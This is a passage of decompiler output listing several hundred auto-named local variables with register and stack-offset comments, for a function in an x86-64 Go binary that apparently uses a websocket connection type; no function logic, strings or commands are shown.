  __int64 v1350; // rbx
  const char *v1351; // rax
  __int64 v1352; // rax
  __int64 v1353; // rax
  char *v1354; // rcx
  __int64 v1355; // rax
  __int64 v1356; // rax
  __int64 v1357; // rax
  __int64 v1358; // rax
  __int64 v1359; // rax
  __int64 v1360; // rax
  __int64 v1361; // rax
  __int64 v1362; // rax
  __int64 v1363; // rax
  __int64 v1364; // rax
  __int64 v1365; // rax
  __int64 v1366; // rax
  __int64 v1367; // rax
  __int64 v1368; // rax
  const char *v1369; // rbx
  __int64 v1370; // rax
  __int64 v1371; // rax
  __int64 v1372; // rax
  __int64 v1373; // rax
  __int64 v1374; // rax
  int v1375; // ecx
  int v1376; // edi
  int v1377; // esi
  int v1378; // r8d
  int v1379; // r9d
  int v1380; // r10d
  int v1381; // r11d
  __int64 v1382; // r10
  __int64 v1383; // rsi
  __int64 v1384; // r11
  __int64 v1385; // rsi
  __int64 v1386; // rcx
  __int64 v1387; // rdx
  __int64 v1388; // rbx
  char v1389; // si
  _QWORD *v1390; // rax
  __int64 v1391; // rsi
  void **v1392; // r11
  _QWORD *v1393; // rax
  void *v1394; // rcx
  __int64 v1395; // rbx
  __int64 v1396; // rax
  __int64 v1397; // rcx
  void **v1398; // r11
  __int64 v1399; // rcx
  __int64 v1400; // rbx
  void **v1401; // r11
  int v1402; // ecx
  int v1403; // edi
  int v1404; // esi
  int v1405; // r8d
  int v1406; // r9d
  int v1407; // r10d
  int v1408; // r11d
  __int64 v1409; // rcx
  _WORD *v1410; // r8
  __int64 v1411; // rax
  __int64 v1412; // rcx
  char v1413; // bl
  __int64 v1414; // rdx
  char *v1415; // rsi
  __int64 v1416; // rax
  __int64 v1417; // rax
  _QWORD *v1418; // rax
  __int64 v1419; // r8
  void **v1420; // r11
  __int64 v1421; // rax
  __int64 v1422; // rax
  char *v1423; // rcx
  __int64 v1424; // rax
  __int64 v1425; // rax
  __int64 v1426; // rax
  __int64 v1427; // rax
  __int64 v1428; // rax
  __int64 v1429; // rax
  _QWORD *v1430; // rax
  __int64 v1431; // r8
  void **v1432; // r11
  __int64 v1433; // rax
  __int64 v1434; // rcx
  __int64 v1435; // rcx
  __int64 v1436; // rbx
  const char *v1437; // rax
  __int64 v1438; // rcx
  __int64 v1439; // rdx
  const char *v1440; // r8
  _BYTE *v1441; // rdx
  char v1442; // si
  char v1443; // al
  char v1444; // si
  char v1445; // al
  _BYTE *v1446; // r9
  _BYTE *v1447; // r9
  bool v1448; // zf
  _BYTE *v1449; // r10
  __int64 v1450; // r13
  _WORD *v1451; // r15
  _BYTE *v1452; // r13
  bool v1453; // zf
  _BYTE *v1454; // rdx
  _BYTE *v1455; // rdx
  __int64 v1456; // rax
  __int64 v1457; // rax
  __int64 v1458; // rsi
  __int64 v1459; // rax
  __int64 v1460; // rcx
  __int64 v1461; // rbx
  __int64 v1462; // rax
  __int64 v1463; // rax
  __int64 v1464; // rax
  __int64 v1465; // rcx
  __int64 v1466; // rbx
  __int64 v1467; // rax
  __int64 v1468; // rax
  __int64 v1469; // rax
  __int64 v1470; // rax
  __int64 v1471; // rcx
  __int64 v1472; // rbx
  const char *v1473; // rax
  __int64 v1474; // rax
  __int64 v1475; // rax
  __int64 v1476; // rax
  __int64 v1477; // rax
  __int64 v1478; // rax
  __int64 v1479; // rbx
  __int64 v1480; // rax
  __int64 v1481; // rax
  __int64 v1482; // rax
  _BYTE *v1483; // r8
  __int64 v1484; // rax
  __int64 v1485; // rax
  __int64 v1486; // rax
  __int64 v1487; // rdx
  _BYTE *v1488; // rsi
  __int64 v1489; // rax
  _BYTE *v1490; // r9
  __int64 v1491; // rax
  __int64 v1492; // rax
  __int64 v1493; // rdx
  __int64 v1494; // rcx
  int v1495; // ecx
  int v1496; // edi
  int v1497; // esi
  int v1498; // r8d
  int v1499; // r9d
  int v1500; // r10d
  int v1501; // r11d
  __int64 v1502; // rax
  __int64 v1503; // r8
  _WORD *v1504; // r9
  __int64 v1505; // rax
  __int64 v1506; // rax
  int v1507; // ecx
  int v1508; // edi
  int v1509; // esi
  int v1510; // r8d
  int v1511; // r9d
  int v1512; // r10d
  int v1513; // r11d
  const char *v1514; // rbx
  __int64 v1515; // rax
  __int64 v1516; // rax
  __int64 v1517; // rax
  __int64 v1518; // rax
  __int64 v1519; // rax
  __int64 v1520; // rax
  const char *v1521; // rbx
  const char *v1522; // rax
  __int64 v1523; // rax
  __int64 v1524; // rax
  __int64 v1525; // rax
  __int64 v1526; // rbx
  unsigned __int64 v1527; // rcx
  __int64 v1528; // rax
  __int64 v1529; // rdx
  void *v1530; // rsi
  void **v1531; // r11
  _QWORD *v1532; // rdx
  __int64 j; // rax
  __int128 v1534; // rdi
  __int64 v1535; // rax
  __int64 v1536; // rbx
  int v1537; // ecx
  int v1538; // edi
  int v1539; // esi
  int v1540; // r8d
  int v1541; // r9d
  int v1542; // r10d
  int v1543; // r11d
  int v1544; // ecx
  int v1545; // edi
  int v1546; // esi
  int v1547; // r8d
  int v1548; // r9d
  int v1549; // r10d
  int v1550; // r11d
  int v1551; // ecx
  int v1552; // edi
  int v1553; // esi
  int v1554; // r8d
  int v1555; // r9d
  int v1556; // r10d
  int v1557; // r11d
  __int64 v1558; // rax
  __int64 v1559; // rax
  __int64 v1560; // rax
  __int64 v1561; // rax
  __int64 v1562; // rax
  __int64 v1563; // rax
  __int64 v1564; // rax
  _BYTE *v1565; // rdx
  __int64 v1566; // rcx
  char *v1567; // rdx
  __int64 v1568; // rax
  __int64 v1569; // rax
  __int64 v1570; // rax
  __int64 v1571; // rcx
  __int64 v1572; // rcx
  _QWORD *v1573; // rax
  __int64 v1574; // rax
  __int64 v1575; // rbx
  uint8 *v1576; // rcx
  void **v1577; // r11
  `*github.com/gorilla/websocket.Conn` *v1578; // rax
  int v1579; // edi
  int v1580; // esi
  int v1581; // r8d
  int v1582; // r9d
  int v1583; // r10d
  int v1584; // r11d
  __int64 v1585; // rdx
  _WORD *v1586; // r13
  __int64 v1587; // rcx
  _WORD *v1588; // r8
  __int64 v1589; // rax
  __int64 v1590; // rax
  __int64 v1591; // rax
  __int64 v1592; // rax
  __int64 v1593; // rax
  __int64 v1594; // rax
  __int64 v1595; // rax
  __int64 v1596; // rax
  __int64 v1597; // rax
  __int64 v1598; // rax
  __int64 v1599; // rax
  __int64 v1600; // rax
  __int64 v1601; // rax
  __int64 v1602; // rax
  __int64 v1603; // rax
  __int64 v1604; // rax
  __int64 v1605; // rdx
  __int64 v1606; // rsi
  __int64 v1607; // rdi
  uint8 *v1608; // r8
  __int64 v1609; // r9
  char *v1610; // r10
  __int64 v1611; // r11
  char *v1612; // r12
  __int64 v1613; // r13
  __int64 v1614; // r15
  __int64 v1615; // rcx
  __int64 v1616; // rcx
  _BYTE *v1617; // r8
  __int64 v1618; // rax
  __int64 v1619; // rcx
  __int64 v1620; // rbx
  char *v1621; // rdx
  __int64 v1622; // rdi
  void *v1623; // r9
  __int64 v1624; // r10
  __int64 v1625; // rdx
  _BYTE *v1626; // rsi
  __int64 v1627; // rdx
  __int64 v1628; // rax
  __int64 v1629; // rax
  const char *v1630; // rcx
  __int64 v1631; // rcx
  __int64 v1632; // rbx
  uint8 *v1633; // rax
  __int64 v1634; // rdx
  __int64 v1635; // r12
  __int64 n; // rcx
  __int64 v1637; // rcx
  __int64 v1638; // rbx
  const char *v1639; // rax
  __int64 v1640; // rdx
  __int64 v1641; // r12
  __int64 m; // rcx
  __int64 v1643; // r13
  __int64 v1644; // rcx
  __int64 v1645; // r8
  __int64 v1646; // rsi
  __int64 v1647; // rcx
  __int64 v1648; // r8
  __int64 v1649; // rcx
  __int64 v1650; // rax
  __int64 v1651; // rax
  __int64 v1652; // rax
  __int64 v1653; // rbx
  char v1654; // al
  __int64 v1655; // rbx
  const char *v1656; // rax
  __int64 v1657; // rcx
  __int64 v1658; // rax
  __int64 v1659; // rax
  _WORD *v1660; // r10
  __int64 v1661; // rbx
  __int64 v1662; // rax
  __int64 v1663; // rax
  __int64 v1664; // rax
  __int64 v1665; // rax
  __int64 v1666; // rax
  __int64 v1667; // rcx
  __int64 v1668; // rdx
  __int64 v1669; // rax
  __int64 v1670; // rax
  __int64 v1671; // rsi
  __int64 v1672; // rdi
  __int64 v1673; // rbx
  __int64 v1674; // rax
  __int64 v1675; // rax
  __int64 v1676; // rax
  __int64 v1677; // rax
  int v1678; // ecx
  int v1679; // edi
  int v1680; // esi
  int v1681; // r8d
  int v1682; // r9d
  int v1683; // r10d
  int v1684; // r11d
  int v1685; // ecx
  int v1686; // edi
  int v1687; // esi
  int v1688; // r8d
  int v1689; // r9d
  int v1690; // r10d
  int v1691; // r11d
  __int64 v1692; // rsi
  __int64 v1693; // rcx
  void **v1694; // rax
  uint8 *v1695; // rdx
  void **v1696; // r11
  __int64 v1697; // rcx
  __int64 v1698; // rdx
  __int64 v1699; // rcx
  __int64 v1700; // rbx
  const char *v1701; // rax
  __int64 v1702; // rax
  __int64 v1703; // rcx
  __int64 v1704; // rdx
  const char *v1705; // rsi
  char v1706; // di
  char v1707; // r8
  __int64 v1708; // rax
  __int64 v1709; // rbx
  __int64 v1710; // rbx
  char v1711; // cl
  const char *v1712; // rax
  char v1713; // dl
  __int64 v1714; // rdi
  __int64 v1715; // rbx
  const char *v1716; // rax
  __int64 v1717; // rbx
  const char *v1718; // rax
  __int64 v1719; // rax
  __int64 v1720; // rax
  __int64 v1721; // rax
  __int64 v1722; // rax
  __int64 v1723; // rax
  __int64 v1724; // rcx
  __int64 v1725; // rdx
  _BYTE *v1726; // rsi
  __int64 v1727; // rdx
  char *v1728; // rsi
  __int64 v1729; // rax
  __int64 v1730; // rax
  __int64 v1731; // rax
  __int64 v1732; // rax
  __int64 v1733; // rax
  __int64 v1734; // rax
  __int64 v1735; // rax
  __int64 v1736; // rax
  __int64 v1737; // rax
  __int64 v1738; // rax
  __int64 v1739; // rax
  __int64 v1740; // rax
  __int64 v1741; // rcx
  __int64 v1742; // rax
  __int64 v1743; // rax
  const char *v1744; // rax
  __int64 v1745; // rax
  __int64 v1746; // rbx
  __int64 v1747; // rax
  __int64 v1748; // rbx
  __int64 v1749; // rax
  __int64 v1750; // rbx
  __int64 v1751; // rax
  __int64 v1752; // rbx
  __int64 v1753; // rax
  __int64 v1754; // rax
  __int64 v1755; // rbx
  __int64 v1756; // rax
  __int64 v1757; // rbx
  __int64 v1758; // rax
  __int64 v1759; // rbx
  __int64 v1760; // rax
  __int64 v1761; // rbx
  __int64 v1762; // rax
  __int64 v1763; // rax
  __int64 v1764; // rbx
  __int64 v1765; // rax
  __int64 v1766; // rbx
  __int64 v1767; // rax
  __int64 v1768; // rbx
  char v1769; // al
  __int64 v1770; // rax
  __int64 v1771; // rbx
  __int64 v1772; // rax
  __int64 v1773; // rbx
  __int64 v1774; // rax
  __int64 v1775; // rbx
  __int64 v1776; // rax
  __int64 v1777; // rbx
  uint8 *v1778; // rax
  __int64 v1779; // rbx
  __int64 v1780; // rax
  __int64 v1781; // rbx
  __int64 v1782; // rax
  __int64 v1783; // rbx
  __int64 v1784; // rcx
  __int64 v1785; // rdi
  const char *v1786; // rax
  __int64 v1787; // rbx
  __int64 v1788; // rax
  __int64 v1789; // rbx
  __int64 v1790; // rax
  __int64 v1791; // rbx
  __int64 v1792; // rax
  __int64 v1793; // rbx
  __int64 v1794; // rax
  __int64 v1795; // rbx
  __int64 v1796; // rax
  __int64 v1797; // rbx
  __int64 v1798; // rax
  __int64 v1799; // rax
  __int64 v1800; // rax
  __int64 v1801; // rbx
  __int64 v1802; // rax
  __int64 v1803; // rax
  __int64 v1804; // rbx
  __int64 v1805; // rax
  __int64 v1806; // rbx
  __int64 v1807; // rax
  __int64 v1808; // rbx
  signed __int64 cap; // rax
  char v1810; // [rsp+69h] [rbp-2A17h]
  char v1811; // [rsp+76h] [rbp-2A0Ah]
  char v1812; // [rsp+77h] [rbp-2A09h]
  char v1813; // [rsp+78h] [rbp-2A08h]
  char v1814; // [rsp+79h] [rbp-2A07h]
  __int16 v1815; // [rsp+7Ah] [rbp-2A06h]
  int v1816; // [rsp+7Ch] [rbp-2A04h]
  __int64 v1817; // [rsp+80h] [rbp-2A00h]
  __int64 v1818; // [rsp+90h] [rbp-29F0h] BYREF
  unsigned __int64 v1819; // [rsp+98h] [rbp-29E8h]
  __int64 v1820; // [rsp+A0h] [rbp-29E0h]
  __int64 v1821; // [rsp+A8h] [rbp-29D8h]
  __int64 v1822; // [rsp+B0h] [rbp-29D0h]
  __int64 v1823; // [rsp+B8h] [rbp-29C8h]
  __int64 v1824; // [rsp+C0h] [rbp-29C0h]
  unsigned __int64 v1825; // [rsp+C8h] [rbp-29B8h]
  __int64 v1826; // [rsp+D0h] [rbp-29B0h]
  __int64 v1827; // [rsp+D8h] [rbp-29A8h]
  __int64 v1828; // [rsp+E0h] [rbp-29A0h]
  __int64 v1829; // [rsp+E8h] [rbp-2998h]
  __int64 v1830; // [rsp+F0h] [rbp-2990h]
  __int64 v1831; // [rsp+F8h] [rbp-2988h]
  __int64 v1832; // [rsp+100h] [rbp-2980h]
  __int64 v1833; // [rsp+108h] [rbp-2978h]
  __int64 v1834; // [rsp+110h] [rbp-2970h]
  __int64 v1835; // [rsp+118h] [rbp-2968h]
  __int64 v1836; // [rsp+120h] [rbp-2960h]
  __int64 v1837; // [rsp+128h] [rbp-2958h]
  __int64 v1838; // [rsp+130h] [rbp-2950h]
  __int64 v1839; // [rsp+138h] [rbp-2948h]
  __int64 v1840; // [rsp+140h] [rbp-2940h]
  __int64 v1841; // [rsp+148h] [rbp-2938h]
  __int64 v1842; // [rsp+150h] [rbp-2930h]
  __int64 v1843; // [rsp+158h] [rbp-2928h]
  __int64 v1844; // [rsp+160h] [rbp-2920h]
  __int64 v1845; // [rsp+168h] [rbp-2918h]
  __int64 v1846; // [rsp+170h] [rbp-2910h]
  __int64 v1847; // [rsp+178h] [rbp-2908h]
  __int64 v1848; // [rsp+180h] [rbp-2900h]
  __int64 v1849; // [rsp+188h] [rbp-28F8h]
  __int64 v1850; // [rsp+190h] [rbp-28F0h]
  __int64 v1851; // [rsp+198h] [rbp-28E8h]
  __int64 v1852; // [rsp+1A0h] [rbp-28E0h]
  __int64 v1853; // [rsp+1A8h] [rbp-28D8h]
  __int64 v1854; // [rsp+1B0h] [rbp-28D0h]
  __int64 v1855; // [rsp+1B8h] [rbp-28C8h]
  __int64 v1856; // [rsp+1C0h] [rbp-28C0h]
  __int64 v1857; // [rsp+1C8h] [rbp-28B8h]
  __int64 v1858; // [rsp+1D0h] [rbp-28B0h]
  __int64 v1859; // [rsp+1D8h] [rbp-28A8h]
  __int64 v1860; // [rsp+1E0h] [rbp-28A0h]
  unsigned __int64 v1861; // [rsp+1E8h] [rbp-2898h]
  __int64 v1862; // [rsp+1F0h] [rbp-2890h]
  __int64 v1863; // [rsp+1F8h] [rbp-2888h]
  __int64 v1864; // [rsp+200h] [rbp-2880h]
  __int64 v1865; // [rsp+208h] [rbp-2878h]
  __int64 v1866; // [rsp+210h] [rbp-2870h]
  __int64 v1867; // [rsp+218h] [rbp-2868h]
  __int64 v1868; // [rsp+220h] [rbp-2860h]
  __int64 v1869; // [rsp+228h] [rbp-2858h]
  __int64 v1870; // [rsp+230h] [rbp-2850h]
  __int64 v1871; // [rsp+238h] [rbp-2848h]
  __int64 v1872; // [rsp+240h] [rbp-2840h]
  __int64 v1873; // [rsp+248h] [rbp-2838h]
  __int64 v1874; // [rsp+250h] [rbp-2830h]
  __int64 v1875; // [rsp+258h] [rbp-2828h]
  __int64 v1876; // [rsp+260h] [rbp-2820h]
  __int64 v1877; // [rsp+268h] [rbp-2818h]
  _BYTE *v1878; // [rsp+270h] [rbp-2810h]
  __int64 v1879; // [rsp+278h] [rbp-2808h]
  __int64 v1880; // [rsp+280h] [rbp-2800h]
  __int64 v1881; // [rsp+288h] [rbp-27F8h]
  __int64 v1882; // [rsp+290h] [rbp-27F0h]
  unsigned __int64 v1883; // [rsp+298h] [rbp-27E8h]
  const char *v1884; // [rsp+2A0h] [rbp-27E0h]
  __int64 v1885; // [rsp+2A8h] [rbp-27D8h]
  __int64 v1886; // [rsp+2B0h] [rbp-27D0h]
  _BYTE *v1887; // [rsp+2B8h] [rbp-27C8h]
  __int64 v1888; // [rsp+2C0h] [rbp-27C0h]
  __int64 v1889; // [rsp+2C8h] [rbp-27B8h]
  __int64 v1890; // [rsp+2D0h] [rbp-27B0h]
  __int64 v1891; // [rsp+2D8h] [rbp-27A8h]
  __int64 v1892; // [rsp+2E0h] [rbp-27A0h]
  __int64 v1893; // [rsp+2E8h] [rbp-2798h]
  __int64 v1894; // [rsp+2F0h] [rbp-2790h]
  __int64 v1895; // [rsp+2F8h] [rbp-2788h]
  __int64 v1896; // [rsp+300h] [rbp-2780h]
  __int64 v1897; // [rsp+308h] [rbp-2778h]
  __int64 v1898; // [rsp+310h] [rbp-2770h]
  __int64 v1899; // [rsp+318h] [rbp-2768h]
  __int64 v1900; // [rsp+320h] [rbp-2760h]
  __int64 v1901; // [rsp+328h] [rbp-2758h]
  __int64 v1902; // [rsp+330h] [rbp-2750h]
  unsigned __int64 v1903; // [rsp+338h] [rbp-2748h]
  __int64 v1904; // [rsp+340h] [rbp-2740h]
  __int64 v1905; // [rsp+348h] [rbp-2738h]
  __int64 v1906; // [rsp+350h] [rbp-2730h]
  __int64 v1907; // [rsp+358h] [rbp-2728h]
  __int64 v1908; // [rsp+360h] [rbp-2720h]
  __int64 v1909; // [rsp+368h] [rbp-2718h]
  __int64 v1910; // [rsp+370h] [rbp-2710h]
  __int64 v1911; // [rsp+378h] [rbp-2708h]
  __int64 v1912; // [rsp+380h] [rbp-2700h]
  __int64 v1913; // [rsp+388h] [rbp-26F8h]
  __int64 v1914; // [rsp+390h] [rbp-26F0h]
  _BYTE *v1915; // [rsp+398h] [rbp-26E8h]
  __int64 v1916; // [rsp+3A0h] [rbp-26E0h]
  __int64 v1917; // [rsp+3A8h] [rbp-26D8h]
  __int64 v1918; // [rsp+3B0h] [rbp-26D0h]
  __int64 v1919; // [rsp+3B8h] [rbp-26C8h]
  __int64 v1920; // [rsp+3C0h] [rbp-26C0h]
  __int64 v1921; // [rsp+3C8h] [rbp-26B8h]
  __int64 v1922; // [rsp+3D0h] [rbp-26B0h]
  __int64 v1923; // [rsp+3D8h] [rbp-26A8h]
  __int64 v1924; // [rsp+3E0h] [rbp-26A0h]
  __int64 v1925; // [rsp+3E8h] [rbp-2698h]
  __int64 v1926; // [rsp+3F0h] [rbp-2690h]
  __int64 v1927; // [rsp+3F8h] [rbp-2688h]
  __int64 v1928; // [rsp+400h] [rbp-2680h]
  __int64 v1929; // [rsp+408h] [rbp-2678h]
  __int64 v1930; // [rsp+410h] [rbp-2670h]
  __int64 v1931; // [rsp+418h] [rbp-2668h]
  __int64 v1932; // [rsp+420h] [rbp-2660h]
  __int64 v1933; // [rsp+428h] [rbp-2658h]
  __int64 v1934; // [rsp+430h] [rbp-2650h]
  __int64 v1935; // [rsp+438h] [rbp-2648h]
  __int64 v1936; // [rsp+440h] [rbp-2640h]
  __int64 v1937; // [rsp+448h] [rbp-2638h]
  __int64 v1938; // [rsp+450h] [rbp-2630h]
  __int64 v1939; // [rsp+458h] [rbp-2628h]
  __int64 v1940; // [rsp+460h] [rbp-2620h]
  __int64 v1941; // [rsp+468h] [rbp-2618h]
  __int64 v1942; // [rsp+470h] [rbp-2610h]
  __int64 v1943; // [rsp+478h] [rbp-2608h]
  __int64 v1944; // [rsp+480h] [rbp-2600h]
  __int64 v1945; // [rsp+488h] [rbp-25F8h]
  __int64 v1946; // [rsp+490h] [rbp-25F0h]
  __int64 v1947; // [rsp+498h] [rbp-25E8h]
  __int64 v1948; // [rsp+4A0h] [rbp-25E0h]
  unsigned __int64 v1949; // [rsp+4A8h] [rbp-25D8h]
  __int64 v1950; // [rsp+4B0h] [rbp-25D0h]
  __int64 v1951; // [rsp+4B8h] [rbp-25C8h]
  __int64 v1952; // [rsp+4C0h] [rbp-25C0h]
  __int64 v1953; // [rsp+4C8h] [rbp-25B8h]
  __int64 v1954; // [rsp+4D0h] [rbp-25B0h]
  __int64 v1955; // [rsp+4D8h] [rbp-25A8h]
  const char *v1956; // [rsp+4E0h] [rbp-25A0h]
  __int64 v1957; // [rsp+4E8h] [rbp-2598h]
  __int64 v1958; // [rsp+4F0h] [rbp-2590h]
  __int64 v1959; // [rsp+4F8h] [rbp-2588h]
  __int64 v1960; // [rsp+500h] [rbp-2580h]
  const char *v1961; // [rsp+508h] [rbp-2578h]
  __int64 v1962; // [rsp+510h] [rbp-2570h]
  __int64 v1963; // [rsp+518h] [rbp-2568h]
  __int64 v1964; // [rsp+520h] [rbp-2560h]
  __int64 v1965; // [rsp+528h] [rbp-2558h]
  __int64 v1966; // [rsp+530h] [rbp-2550h]
  __int64 v1967; // [rsp+538h] [rbp-2548h]
  __int64 v1968; // [rsp+540h] [rbp-2540h]
  __int64 v1969; // [rsp+548h] [rbp-2538h]
  const char *v1970; // [rsp+550h] [rbp-2530h]
  const char *v1971; // [rsp+558h] [rbp-2528h]
  __int64 v1972; // [rsp+560h] [rbp-2520h]
  __int64 v1973; // [rsp+568h] [rbp-2518h]
  __int64 v1974; // [rsp+570h] [rbp-2510h]
  __int64 v1975; // [rsp+578h] [rbp-2508h]
  __int64 v1976; // [rsp+580h] [rbp-2500h]
  __int64 v1977; // [rsp+588h] [rbp-24F8h]
  __int64 v1978; // [rsp+590h] [rbp-24F0h]
  __int64 v1979; // [rsp+598h] [rbp-24E8h]
  __int64 v1980; // [rsp+5A0h] [rbp-24E0h]
  __int64 v1981; // [rsp+5A8h] [rbp-24D8h]
  __int64 v1982; // [rsp+5B0h] [rbp-24D0h]
  __int64 v1983; // [rsp+5B8h] [rbp-24C8h]
  __int64 v1984; // [rsp+5C0h] [rbp-24C0h]
  __int64 v1985; // [rsp+5C8h] [rbp-24B8h]
  __int64 v1986; // [rsp+5D0h] [rbp-24B0h]
  __int64 v1987; // [rsp+5D8h] [rbp-24A8h]
  __int64 v1988; // [rsp+5E0h] [rbp-24A0h]
  __int64 v1989; // [rsp+5E8h] [rbp-2498h]
  __int64 v1990; // [rsp+5F0h] [rbp-2490h]
  __int64 v1991; // [rsp+5F8h] [rbp-2488h]
  __int64 v1992; // [rsp+600h] [rbp-2480h]
  __int64 v1993; // [rsp+608h] [rbp-2478h]
  __int64 v1994; // [rsp+610h] [rbp-2470h]
  __int64 v1995; // [rsp+618h] [rbp-2468h]
  __int64 v1996; // [rsp+620h] [rbp-2460h]
  __int64 v1997; // [rsp+628h] [rbp-2458h]
  __int64 v1998; // [rsp+630h] [rbp-2450h]
  __int64 v1999; // [rsp+638h] [rbp-2448h]
  __int64 v2000; // [rsp+640h] [rbp-2440h]
  __int64 v2001; // [rsp+648h] [rbp-2438h]
  __int64 v2002; // [rsp+650h] [rbp-2430h]
  __int64 v2003; // [rsp+658h] [rbp-2428h]
  __int64 v2004; // [rsp+660h] [rbp-2420h]
  __int64 v2005; // [rsp+668h] [rbp-2418h]
  __int64 v2006; // [rsp+670h] [rbp-2410h]
  __int64 v2007; // [rsp+678h] [rbp-2408h]
  __int64 v2008; // [rsp+680h] [rbp-2400h]
  __int64 v2009; // [rsp+688h] [rbp-23F8h]
  __int64 v2010; // [rsp+690h] [rbp-23F0h]
  __int64 v2011; // [rsp+698h] [rbp-23E8h]
  __int64 v2012; // [rsp+6A0h] [rbp-23E0h]
  __int64 v2013; // [rsp+6A8h] [rbp-23D8h]
  __int64 v2014; // [rsp+6B0h] [rbp-23D0h]
  __int64 v2015; // [rsp+6B8h] [rbp-23C8h]
  __int64 v2016; // [rsp+6C0h] [rbp-23C0h]
  const char *v2017; // [rsp+6C8h] [rbp-23B8h]
  __int64 v2018; // [rsp+6D0h] [rbp-23B0h]
  const char *v2019; // [rsp+6D8h] [rbp-23A8h]
  __int64 v2020; // [rsp+6E0h] [rbp-23A0h]
  __int64 v2021; // [rsp+6E8h] [rbp-2398h]
  __int64 v2022; // [rsp+6F0h] [rbp-2390h]
  const char *v2023; // [rsp+6F8h] [rbp-2388h]
  __int64 v2024; // [rsp+700h] [rbp-2380h]
  __int64 v2025; // [rsp+708h] [rbp-2378h]
  __int64 v2026; // [rsp+710h] [rbp-2370h]
  __int64 v2027; // [rsp+718h] [rbp-2368h]
  __int64 v2028; // [rsp+720h] [rbp-2360h]
  __int64 v2029; // [rsp+728h] [rbp-2358h]
  __int64 v2030; // [rsp+730h] [rbp-2350h]
  __int64 v2031; // [rsp+738h] [rbp-2348h]
  __int64 v2032; // [rsp+740h] [rbp-2340h]
  __int64 v2033; // [rsp+748h] [rbp-2338h]
  __int64 v2034; // [rsp+750h] [rbp-2330h]
  __int64 v2035; // [rsp+758h] [rbp-2328h]
  __int64 v2036; // [rsp+760h] [rbp-2320h]
  __int64 v2037; // [rsp+768h] [rbp-2318h]
  __int64 v2038; // [rsp+770h] [rbp-2310h]
  __int64 v2039; // [rsp+778h] [rbp-2308h]
  __int64 v2040; // [rsp+780h] [rbp-2300h]
  __int64 v2041; // [rsp+788h] [rbp-22F8h]
  __int64 v2042; // [rsp+790h] [rbp-22F0h]
  __int64 v2043; // [rsp+798h] [rbp-22E8h]
  __int64 v2044; // [rsp+7A0h] [rbp-22E0h]
  __int64 v2045; // [rsp+7A8h] [rbp-22D8h]
  __int64 v2046; // [rsp+7B0h] [rbp-22D0h]
  __int64 v2047; // [rsp+7B8h] [rbp-22C8h]
  __int64 v2048; // [rsp+7C0h] [rbp-22C0h]
  __int64 v2049; // [rsp+7C8h] [rbp-22B8h]
  __int64 v2050; // [rsp+7D0h] [rbp-22B0h]
  __int64 v2051; // [rsp+7D8h] [rbp-22A8h]
  __int64 v2052; // [rsp+7E0h] [rbp-22A0h]
  signed __int64 v2053; // [rsp+7E8h] [rbp-2298h]
  signed __int64 v2054; // [rsp+7F0h] [rbp-2290h]
  __int64 v2055; // [rsp+7F8h] [rbp-2288h]
  __int64 v2056; // [rsp+800h] [rbp-2280h]
  __int64 v2057; // [rsp+808h] [rbp-2278h]
  __int64 v2058; // [rsp+810h] [rbp-2270h]
  __int64 v2059; // [rsp+818h] [rbp-2268h]
  __int64 v2060; // [rsp+820h] [rbp-2260h]
  __int64 v2061; // [rsp+828h] [rbp-2258h]
  __int64 v2062; // [rsp+830h] [rbp-2250h]
  __int64 v2063; // [rsp+838h] [rbp-2248h]
  __int64 v2064; // [rsp+840h] [rbp-2240h]
  __int64 v2065; // [rsp+848h] [rbp-2238h]
  __int64 v2066; // [rsp+850h] [rbp-2230h]
  __int64 v2067; // [rsp+858h] [rbp-2228h]
  __int64 v2068; // [rsp+860h] [rbp-2220h]
  __int64 v2069; // [rsp+868h] [rbp-2218h]
  __int64 v2070; // [rsp+870h] [rbp-2210h]
  __int64 v2071; // [rsp+878h] [rbp-2208h]
  __int64 v2072; // [rsp+880h] [rbp-2200h]
  char *v2073; // [rsp+888h] [rbp-21F8h]
  unsigned __int64 v2074; // [rsp+890h] [rbp-21F0h]
  __int64 v2075; // [rsp+898h] [rbp-21E8h]
  __int64 v2076; // [rsp+8A0h] [rbp-21E0h]
  __int64 v2077; // [rsp+8A8h] [rbp-21D8h]
  __int64 v2078; // [rsp+8B0h] [rbp-21D0h]
  __int64 v2079; // [rsp+8B8h] [rbp-21C8h]
  __int64 v2080; // [rsp+8C0h] [rbp-21C0h]
  __int64 v2081; // [rsp+8C8h] [rbp-21B8h]
  __int64 v2082; // [rsp+8D0h] [rbp-21B0h]
  __int64 v2083; // [rsp+8D8h] [rbp-21A8h]
  __int64 v2084; // [rsp+8E0h] [rbp-21A0h]
  __int64 len; // [rsp+8E8h] [rbp-2198h]
  __int64 v2086; // [rsp+8F0h] [rbp-2190h]
  char v2087; // [rsp+8F8h] [rbp-2188h] BYREF
  char v2088[32]; // [rsp+918h] [rbp-2168h] BYREF
  char v2089; // [rsp+938h] [rbp-2148h] BYREF
  char v2090[32]; // [rsp+958h] [rbp-2128h] BYREF
  char v2091[32]; // [rsp+978h] [rbp-2108h] BYREF
  char v2092[32]; // [rsp+998h] [rbp-20E8h] BYREF
  char v2093[32]; // [rsp+9B8h] [rbp-20C8h] BYREF
  char v2094[32]; // [rsp+9D8h] [rbp-20A8h] BYREF
  char v2095; // [rsp+9F8h] [rbp-2088h] BYREF
  char v2096[32]; // [rsp+A18h] [rbp-2068h] BYREF
  char v2097; // [rsp+A38h] [rbp-2048h] BYREF
  _QWORD *v2098; // [rsp+A50h] [rbp-2030h]
  __int64 v2099; // [rsp+A80h] [rbp-2000h]
  __int64 v2100; // [rsp+A88h] [rbp-1FF8h]
  __int64 v2101; // [rsp+A90h] [rbp-1FF0h]
  __int64 v2102; // [rsp+A98h] [rbp-1FE8h]
  __int64 v2103; // [rsp+AA0h] [rbp-1FE0h]
  __int64 v2104; // [rsp+AA8h] [rbp-1FD8h]
  __int64 v2105; // [rsp+AB0h] [rbp-1FD0h]
  __int64 v2106; // [rsp+AB8h] [rbp-1FC8h]
  __int64 v2107; // [rsp+AC0h] [rbp-1FC0h]
  __int64 v2108; // [rsp+AC8h] [rbp-1FB8h]
  __int64 v2109; // [rsp+AD0h] [rbp-1FB0h]
  __int64 v2110; // [rsp+AD8h] [rbp-1FA8h]
  __int64 v2111; // [rsp+AE0h] [rbp-1FA0h]
  __int64 v2112; // [rsp+AE8h] [rbp-1F98h]
  __int64 v2113; // [rsp+AF0h] [rbp-1F90h]
  __int64 v2114; // [rsp+AF8h] [rbp-1F88h]
  signed __int64 v2115; // [rsp+B00h] [rbp-1F80h]
  __int64 v2116; // [rsp+B08h] [rbp-1F78h]
  __int64 v2117; // [rsp+B10h] [rbp-1F70h]
